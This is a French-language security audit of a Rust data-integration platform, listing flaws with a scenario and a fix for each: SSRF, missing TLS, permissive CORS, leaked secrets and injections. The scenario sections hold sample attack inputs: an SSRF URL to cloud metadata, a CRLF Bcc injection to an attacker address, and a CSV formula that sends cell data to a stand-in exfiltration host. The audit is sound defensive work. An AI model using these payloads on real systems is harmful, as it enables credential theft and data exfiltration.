# Sécurité

> Classé par gravité décroissante. Chaque entrée : problème → scénario → recommandation.

## Ce qui est déjà bien fait (à préserver)

Avant les failles, il faut souligner un socle solide — ne pas régresser dessus :

- **Mots de passe** : Argon2 avec sel aléatoire ([password.rs](../integrateur-api/src/auth/password.rs)), vérification via `verify_password`. Politique de force minimale.
- **Secrets de connexion** : AES-256-GCM, nonce aléatoire par chiffrement, tag d'authenticité vérifié ([crypto.rs](../integrateur-api/src/crypto.rs)). Jamais restitués par l'API (`credentials_encrypted IS NOT NULL AS has_credentials`, [connections.rs:16](../integrateur-api/src/handlers/connections.rs#L16)).
- **Refresh tokens** : opaques (~244 bits), **stockés hachés SHA-256**, **rotation** à chaque usage via `DELETE … RETURNING` ([auth.rs:133](../integrateur-api/src/handlers/auth.rs#L133), [tokens.rs](../integrateur-api/src/auth/tokens.rs)).
- **RBAC** cohérent : hiérarchie org/workspace, admin org implicite, **404 (et non 403) quand non-membre** pour ne pas révéler l'existence des ressources ([rbac.rs](../integrateur-api/src/rbac.rs)).
- **Anti-énumération de comptes** au login (message identique, [auth.rs:113](../integrateur-api/src/handlers/auth.rs#L113)).
- **SQL paramétré** partout côté API (sqlx `bind`) ; côté moteur, identifiants validés par `quote_ident` strict et valeurs liées ([connectors.rs:792](../integrateur-engine/src/connectors.rs#L792)).
- **Sandbox WASM** sérieuse : fuel CPU, `StoreLimits` mémoire, WASI limité à stdio (pas de FS/réseau/horloge), sortie plafonnée ([scripts.rs:168](../integrateur-engine/src/scripts.rs#L168)).
- **Sandbox fichiers** : refus des chemins absolus et de `..` ([connectors.rs:243](../integrateur-engine/src/connectors.rs#L243), même règle pour SQLite et plugins).
- **OAuth** : `state` anti-rejeu consommé atomiquement, support PKCE ([oauth.rs:126](../integrateur-api/src/handlers/oauth.rs#L126)).

---

## S1 — SSRF : connecteurs sans filtrage des adresses internes {#s1}
**Gravité : Élevée** (Critique si le moteur tourne sur une VM cloud avec rôle IAM)

Les connecteurs HTTP et bases de données acceptent une **URL/hôte arbitraire**
fourni dans la config de connexion, sans aucune liste blanche ni blocage des
plages internes.

- `http_request` ne vérifie que le schéma `http(s)` ([connectors.rs:430](../integrateur-engine/src/connectors.rs#L430)).
- `oauth_request` : méthode + URL + en-têtes + corps arbitraires, avec le jeton bearer joint ([rest.rs:554](../integrateur-engine/src/connectors/rest.rs#L554)).
- `supabase`, `nocodb`, `snowflake`, `graphql`, `baserow` : `url`/`account` libres ([rest.rs](../integrateur-engine/src/connectors/rest.rs)).
- PostgreSQL / MySQL / SQL Server / Mongo / Redis : `host` libre.

**Scénario** : un utilisateur `editor` d'un workspace crée une connexion HTTP vers
`http://169.254.169.254/latest/meta-data/iam/security-credentials/` (métadonnées
AWS) ou `http://localhost:8080/api/...`, `http://10.0.0.5:6379`, etc., puis lance
le workflow (ou clique simplement sur **Tester** / **Introspecter**, qui appellent
déjà le moteur — [connections.rs:209](../integrateur-api/src/handlers/connections.rs#L209)).
Le moteur émet la requête depuis l'intérieur du réseau et renvoie la réponse dans
les données du nœud → exfiltration de secrets cloud / accès aux services internes.

**Tension de conception** : un intégrateur de données *doit* pouvoir joindre des
hôtes arbitraires. Le but n'est pas d'interdire, mais de contrôler.

**Recommandation** :
- Résolution DNS + blocage des IP **loopback, link-local (169.254/16, fe80::), RFC1918, ULA, multicast, `0.0.0.0`** avant d'émettre (paramétrable : `ALLOW_PRIVATE_EGRESS=false` par défaut).
- Idéalement au niveau de la construction du `reqwest::Client` (résolveur custom) pour couvrir aussi les redirections et le rebinding DNS.
- Optionnel : liste blanche de domaines/CIDR par instance ou par workspace.
- Documenter le risque pour les déploiements auto-hébergés.

## S2 — TLS désactivé vers les bases de données {#s2}
**Gravité : Élevée**

- PostgreSQL : `cfg.connect(tokio_postgres::NoTls)` — commentaire « v1 réseau interne » ([connectors.rs:674](../integrateur-engine/src/connectors.rs#L674)).
- SQL Server : `cfg.trust_cert()` — **accepte n'importe quel certificat** ([mssql.rs:34](../integrateur-engine/src/connectors/mssql.rs#L34)).
- MySQL : URL sqlx sans TLS forcé ([sql.rs:315](../integrateur-engine/src/connectors/sql.rs#L315)) — _à confirmer_.
- FTP/mail/mongo/redis : vérification TLS à auditer (_à confirmer_).

**Scénario** : la cible est une BDD **externe** (SaaS, autre datacenter). Les
identifiants et données transitent en clair, ou via un canal non authentifié →
interception / MITM et vol de credentials.

**Recommandation** : TLS par défaut (rustls) avec vérification de certificat ;
option explicite `sslmode`/`tls=require|verify-full` par connexion ; ne conserver
`trust_cert`/`NoTls` que comme choix opt-in clairement affiché dans l'UI.

## S3 — CORS permissif en production {#s4}
**Gravité : Élevée**

Quand `CORS_ALLOWED_ORIGIN` n'est pas définie, le middleware renvoie
`Cors::permissive()` ([middleware.rs:14](../integrateur-api/src/middleware.rs#L14)).
Or le `docker-compose.yml` de production **ne définit pas** cette variable pour le
service `api` ([docker-compose.yml:19](../integrateur-deploy/docker-compose.yml#L19)).

**Scénario** : l'instance déployée telle quelle accepte les requêtes cross-origin
de n'importe quel site. Combiné à un token accessible en JS (voir [S9](#s9)), cela
élargit la surface d'attaque (CSRF-like sur API, abus depuis un site tiers).

**Recommandation** : refuser de démarrer en mode production sans origine explicite,
ou basculer sur une politique restrictive par défaut. Câbler `CORS_ALLOWED_ORIGIN`
dans le compose et la doc d'installation.

## S4 — TLS / HSTS / CSP désactivés par défaut {#s5}
**Gravité : Élevée**

Le reverse proxy n'écoute qu'en **HTTP port 80** ; `443`, HSTS et CSP sont commentés
([nginx.conf](../integrateur-deploy/nginx/nginx.conf), [docker-compose.yml:7](../integrateur-deploy/docker-compose.yml#L7)).

**Scénario** : identifiants, JWT et refresh tokens circulent en clair ; aucune CSP
pour limiter un éventuel XSS.

**Recommandation** : fournir une configuration TLS « batteries incluses »
(Let's Encrypt / certificats montés) activée par défaut ou fortement guidée ;
activer `X-Frame-Options` (déjà présent), **HSTS** et une **CSP** stricte
(`default-src 'self'`) dès que le TLS est en place.

## S5 — Absence de limitation de débit (brute-force / abus) {#s6}
**Gravité : Moyenne**

`/api/auth/login` journalise les tentatives ([auth.rs:104](../integrateur-api/src/handlers/auth.rs#L104))
mais **ne les limite pas**. Idem `/register`, `/refresh`, et surtout les
**webhooks** publics ([triggers.rs:454](../integrateur-api/src/handlers/triggers.rs#L454)).

**Scénario** : brute-force en ligne sur les mots de passe ; ou déclenchement massif
d'un webhook → exécutions en cascade (abus de ressources / coût).

**Recommandation** : limitation par IP + par compte (ex. `actix-governor`),
back-off progressif, et lockout temporaire après N échecs ; quota/débit sur les
webhooks. Envisager un CAPTCHA après plusieurs échecs.

## S6 — gRPC du moteur sans authentification {#s7}
**Gravité : Moyenne** (atténuée : port non exposé publiquement)

`EngineServiceServer` n'exige aucun jeton/mTLS ([grpc.rs](../integrateur-engine/src/grpc.rs)),
et écoute sur `0.0.0.0:50051` ([config.rs:20](../integrateur-engine/src/config.rs#L20)).
Le compose ne publie pas ce port (réseau Docker interne uniquement) — c'est ce qui
réduit le risque aujourd'hui.

**Scénario** : sur un réseau plat, un déploiement hors Docker, ou un conteneur
compromis, quiconque atteint `:50051` peut exécuter des pipelines arbitraires,
lancer des scripts, et **lire les credentials transmis en clair** dans
`ExecuteRequest.connections`.

**Recommandation** : jeton partagé API↔moteur (intercepteur tonic) ou mTLS ; lier
le moteur à `127.0.0.1` quand l'API est co-localisée ; ne jamais publier `:50051`.

## S7 — Jeton de rafraîchissement en `localStorage` {#s9}
**Gravité : Moyenne**

L'access token est en mémoire (bien), mais le refresh token (7 j) est en
`localStorage` ([auth.ts:23](../integrateur-frontend/src/lib/stores/auth.ts#L23)).
Sans CSP active (voir [S4](#s5)), un XSS permet de le voler et de conserver un accès
via rotation.

**Recommandation** : cookie **httpOnly + Secure + SameSite=Strict** pour le refresh
token (le mieux), ou a minima une CSP stricte + réduction de la durée de vie.

## S8 — Access tokens non révoqués au changement de mot de passe {#s10}
**Gravité : Moyenne** — _à confirmer dans [users.rs](../integrateur-api/src/handlers/users.rs)_

Les sessions (refresh) sont révocables, mais un JWT d'accès déjà émis reste valide
jusqu'à 15 min ([jwt.rs:10](../integrateur-api/src/auth/jwt.rs#L10)). Après un
changement de mot de passe / une révocation de session, une fenêtre subsiste.

**Recommandation** : accepter la fenêtre de 15 min comme compromis assumé, **ou**
ajouter un `token_version`/`password_changed_at` vérifié dans l'extracteur JWT
([extractor.rs](../integrateur-api/src/auth/extractor.rs)) pour invalider immédiatement.

## S9 — Fuites d'information dans les messages d'erreur {#s12}
**Gravité : Faible/Moyenne**

- Les messages serveur des BDD sont remontés tels quels au client (tests/introspection, ex. [connectors.rs:678](../integrateur-engine/src/connectors.rs#L678)).
- Le callback OAuth place le message d'erreur dans l'URL de redirection ([oauth.rs:97](../integrateur-api/src/handlers/oauth.rs#L97)).

**Recommandation** : messages génériques côté client, détails uniquement dans les
logs serveur. Utile pour l'ergonomie mais à filtrer.

## S10 — SQL « libre » côté connecteurs (intentionnel, à cadrer) {#s13}
**Gravité : Faible (information)**

`pg_exec_statement` / `pg_call_procedure` exécutent du SQL fourni par
l'utilisateur via `batch_execute` (multi-instructions) ([connectors.rs:604](../integrateur-engine/src/connectors.rs#L604)).
C'est une fonctionnalité *power-user* assumée, cadrée par le RBAC (workspace) et
par `quote_ident`. `sql_literal` échappe correctement les quotes
([connectors.rs:638](../integrateur-engine/src/connectors.rs#L638)) — mais dépend de
`standard_conforming_strings=on` (défaut PostgreSQL).

**Recommandation** : conserver, mais tracer (audit) ces exécutions et documenter
que « write/statement » donne un accès SQL complet à la connexion.

---

# Compléments — revue approfondie multi-agents (2026-07-20)

> Deuxième passe couvrant les fichiers non lus lors de l'audit manuel initial :
> cœur du moteur (`expr`, `template`, `vars`, `transform`, `parsers`, `nodes`,
> `orchestrator`, `checkpoint`), connecteurs restants (mongo, redis, ftp, sftp,
> mail, google, microsoft, watch, introspect, test), et handlers API restants
> (users, orgs, workspaces, projects, templates, triggers, executions, stats,
> audit, notifications, plugins, presets, settings + modules support).

## Confirmations rassurantes (vérifié négatif)

- **Aucun IDOR horizontal** : chaque handler prenant un `{id}` appelle `require_org`/`require_ws`/`require_template` **avant** d'agir, et les mutations de sous-ressources ajoutent `AND <parent>_id = $n`. Vérifié en particulier sur `executions` (get/logs/cancel/resume par execution_id) et `notifications`.
- **Aucune injection SQL** dans les handlers : tous les `format!` n'assemblent que des constantes internes ; le tri dynamique de `projects::list` est en **liste blanche** ; la période de `stats` est validée puis bindée.
- **Aucune élévation de privilège** : `change_member_role` refuse d'attribuer `owner`, protège le dernier admin d'org, `add_member` exige que la cible soit déjà dans l'org.
- **Évaluateur d'expressions `expr.rs`** : parseur maison sans `eval`/accès système ; `row.*` uniquement, tout autre identifiant → `Null`. Pas d'exécution de code.
- **Sous-templates** bornés (`MAX_DEPTH = 5`), **cycles** rejetés au parsing, **chemins de checkpoint** assainis, **désérialisation** checkpoint via serde (pas de code arbitraire).
- **IMAP** : validation TLS active (native-tls) ; **Outlook/Teams** envoient du JSON structuré (pas d'injection d'en-tête). Posture d'**index SQL solide** (sessions, triggers, executions, audit, login_logs, inbox…).

## S11 — `{{env.*}}` sans allowlist : fuite des variables d'environnement de l'hôte
**Gravité : Élevée**

`vars.rs` résout `{{env.NOM}}` en lisant **n'importe quelle** variable d'environnement
du process moteur, sans liste blanche ([vars.rs:88](../integrateur-engine/src/vars.rs#L88)).
Or le moteur héberge typiquement des secrets (URL BDD, clés cloud, tokens).

**Scénario** : un auteur de template place `{{env.AWS_SECRET_ACCESS_KEY}}` ou
`{{env.DATABASE_URL}}` dans un champ de nœud (la substitution parcourt toute la
config), puis l'exfiltre via `connector/http_request` ou `connector/file_write`.
Aggravé par le gRPC moteur sans authentification ([S6](#s7)).

**Recommandation** : restreindre `env.*` à une allowlist explicite ou à un préfixe
réservé (`INTEGRATEUR_PUBLIC_*`) ; refuser le reste par défaut. Ne jamais exposer
l'environnement brut de l'hôte à un template.

## S12 — SFTP : clé hôte SSH acceptée aveuglément
**Gravité : Élevée**

`check_server_key` retourne toujours `Ok(true)` ([sftp.rs:24](../integrateur-engine/src/connectors/sftp.rs#L24)) —
aucune vérification `known_hosts`/TOFU. Idem via `watch.rs` (polling) et `test.rs`.

**Scénario** : un attaquant en MITM (DNS/ARP spoofing) présente sa propre clé
hôte ; le client s'authentifie **mot de passe en clair** contre le serveur pirate →
vol des identifiants SFTP + altération/exfiltration des fichiers.

**Recommandation** : vérifier l'empreinte serveur contre une valeur attendue stockée
dans la connexion, ou TOFU persistant ; refuser les clés inconnues par défaut.

## S13 — FTP en clair, aucun FTPS
**Gravité : Élevée**

`FtpStream::connect` sans TLS ([ftp.rs:48](../integrateur-engine/src/connectors/ftp.rs#L48)) :
identifiants et données transitent en clair.

**Recommandation** : proposer FTPS (`into_secure`) ; refuser les connexions non
chiffrées hors LAN de confiance ; a minima rendre le choix explicite et documenté.

## S14 — `GET /settings/instance` sans contrôle admin → fuite de secrets
**Gravité : Moyenne (Élevée si secrets SMTP présents)**

`get_instance` n'exige aucun rôle admin (`_user: AuthUser`) et renvoie **toutes** les
clés de `settings_instance` ([settings.rs:20](../integrateur-api/src/handlers/settings.rs#L20)),
alors que `put_instance` exige `is_admin`. Or `notifier.rs` lit `smtp_host/user/password/…`
depuis cette même table ([notifier.rs:129](../integrateur-api/src/notifier.rs#L129)).

**Scénario** : un simple `viewer` appelle l'endpoint et récupère `smtp_password` et
toute autre config d'instance.

**Recommandation** : exiger `require_instance_admin` sur `get_instance` (ou filtrer
la réponse sur une allowlist de clés non sensibles) ; stocker les secrets SMTP
chiffrés, hors table de settings en clair.

## S15 — SSRF via le webhook de notification
**Gravité : Moyenne à Élevée** (même famille que [S1](#s1))

L'URL de webhook de notification n'est validée que sur le préfixe `http(s)://`
([notifier.rs:180](../integrateur-api/src/notifier.rs#L180), création [notifications.rs:61](../integrateur-api/src/handlers/notifications.rs#L61)).
Un `editor` la pointe vers `169.254.169.254`/`localhost`/un service interne ;
l'exécution déclenche le POST sortant. La signature HMAC n'atténue rien (secret
contrôlé par l'attaquant).

**Recommandation** : appliquer le même filtrage d'IP privées/loopback/link-local
qu'en [S1](#s1), y compris sur les redirections, dès la validation à la création.
Note connexe (Faible) : `notifier::email` permet à un `editor` d'envoyer des mails
arbitraires via le SMTP d'instance (abus/spam).

## S16 — Injection d'en-têtes SMTP (CRLF) — Gmail
**Gravité : Moyenne**

`to` et `subject` sont injectés bruts dans le message RFC822
([google.rs:302](../integrateur-engine/src/connectors/google.rs#L302)).

**Scénario** : `subject = "Facture\r\nBcc: exfil@attacker.com"` → copie cachée de
tous les envois. (Outlook/Teams non concernés : JSON structuré.)

**Recommandation** : rejeter/neutraliser `\r` et `\n` dans `to`/`subject` ; encoder
les en-têtes (MIME encoded-word) et valider les adresses.

## S17 — Mongo/Redis : TLS non imposé + mot de passe non URL-encodé
**Gravité : Moyenne**

- TLS non forcé : `mongodb://…` sans `tls=true` ([mongo.rs:118](../integrateur-engine/src/connectors/mongo.rs#L118)), `redis://…` au lieu de `rediss://` ([redis.rs:139](../integrateur-engine/src/connectors/redis.rs#L139)).
- **Mot de passe interpolé brut** dans l'URI (mongo/redis + `sql.rs::mysql_url` [sql.rs:327](../integrateur-engine/src/connectors/sql.rs#L327)) : un mot de passe contenant `@`/`/` (ex. `secret@evil.host`) casse le parsing d'URL et peut **rediriger la connexion** vers un hôte contrôlé par l'attaquant.

**Recommandation** : construire les connexions via l'API structurée (options) ou
percent-encoder `user`/`password` ; supporter/forcer TLS.

## S18 — Injection d'opérateurs NoSQL (`$where`, `$function`) — Mongo
**Gravité : Moyenne (conditionnelle)**

Le `filter` de config est converti tel quel en `Document` et passé à `find`
([mongo.rs:43](../integrateur-engine/src/connectors/mongo.rs#L43)). Si le filtre est
construit à partir de données de workflow non fiables, un `{"$where": "…js…"}`
s'exécute côté serveur Mongo.

**Recommandation** : rejeter les clés d'opérateurs dangereux (`$where`, `$function`,
`$accumulator`) dans les filtres dynamiques ; documenter que `filter` doit être statique.

## S19 — CSV injection (formules) à l'export
**Gravité : Moyenne**

Les valeurs sont écrites telles quelles, sans neutraliser les cellules commençant
par `= + - @` (formules Excel/Sheets) : côté moteur `write_csv`
([parsers.rs:147](../integrateur-engine/src/parsers.rs#L147)) **et** côté export
d'audit ([audit.rs:77](../integrateur-api/src/handlers/audit.rs#L77), qui de plus
n'échappe pas les virgules).

**Scénario** : une donnée `=HYPERLINK("http://exfil/?"&A1)` s'exécute à l'ouverture
du fichier par un opérateur.

**Recommandation** : préfixer d'une apostrophe toute cellule débutant par `= + - @ \t \r` ;
pour l'audit, utiliser une vraie sérialisation CSV (quoting systématique).

## S20 — Récursion non bornée de l'évaluateur d'expressions (stack overflow)
**Gravité : Moyenne**

Le parseur à descente récursive de `expr.rs` n'a aucune limite de profondeur
(`parse_operand`/`parse_unary`). Une condition `((((…))))` ou `!!!!…!row` très
imbriquée fait paniquer le thread — amplifié par l'évaluation **par ligne**.

**Recommandation** : borner la profondeur (compteur, `bail!` au-delà de ~128) et/ou
plafonner la longueur de l'expression.

## S21 — DoS mémoire : limites non appliquées au pipeline natif
**Gravité : Moyenne**

- `max_memory_mb` n'est appliqué qu'aux **scripts WASM** ; le pipeline de données natif (`Batch = Vec<Value>` en mémoire, jointures, agrégations, previews, checkpoints) n'a **aucun plafond** → OOM du moteur (multi-tenant). Voir aussi [P3](03-performance.md#p3).
- Parsers sans plafond de lignes/octets ([parsers.rs](../integrateur-engine/src/parsers.rs)) ; **YAML bomb** possible (expansion d'alias, `serde_yaml`).
- Lecture de logs API qui charge tout le fichier en RAM ([executions.rs:409](../integrateur-api/src/handlers/executions.rs#L409)).
- Redis `KEYS *` bloquant sur grosse base ([redis.rs:40](../integrateur-engine/src/connectors/redis.rs#L40)) → utiliser `SCAN`.
- Mongo `try_collect()` sans `limit` ([mongo.rs:54](../integrateur-engine/src/connectors/mongo.rs#L54)).

**Recommandation** : budget mémoire/lignes global par exécution (échec propre au-delà) ;
plafonds de taille sur parsers et téléchargements ; lecture de logs en flux
(`BufReader::lines()`) ; `SCAN`/`limit` côté connecteurs.

## S22 — Durcissements de faible gravité
**Gravité : Faible**

- **Webhook entrant** : si `secret_hash` est NULL, l'authentification est entièrement sautée ([triggers.rs:477](../integrateur-api/src/handlers/triggers.rs#L477)). Non atteignable via l'API normale (un secret est toujours généré), mais refuser explicitement `secret_hash IS NULL` en défense en profondeur. Comparaison de hachage non constant-time (peu exploitable).
- **Mode debug** : pas de timeout ni d'annulation temporelle ([debug.rs](../integrateur-engine/src/connectors/../debug.rs)) — appliquer les mêmes bornes qu'en exécution normale.
- **`workspaces::change_member_role`/`remove_member`** : pas de garde « dernier admin » ni de log d'audit (contrairement aux orgs) — disponibilité, pas sécurité.
- Interpolation non encodée de segments d'URL/path (google/microsoft/introspect/watch) : impact borné au périmètre du jeton OAuth, mais valider/encoder les identifiants.

---

### Vérifications complémentaires suggérées
- TLS des connecteurs `mysql`, `mongo`, `redis`, `ftp`, `mail`, `google`, `microsoft`.
- `users.rs` : invalidation des sessions au changement de mot de passe, endpoint de gestion des sessions.
- Endpoint `debug` (WebSocket) : déjà protégé par JWT en query + RBAC editor ([debug.rs:53](../integrateur-api/src/handlers/debug.rs#L53)) — vérifier l'expiration du token en query.
- Décompression / bombes zip / regex catastrophiques dans `parsers.rs` et `read_excel` (taille max d'entrée).
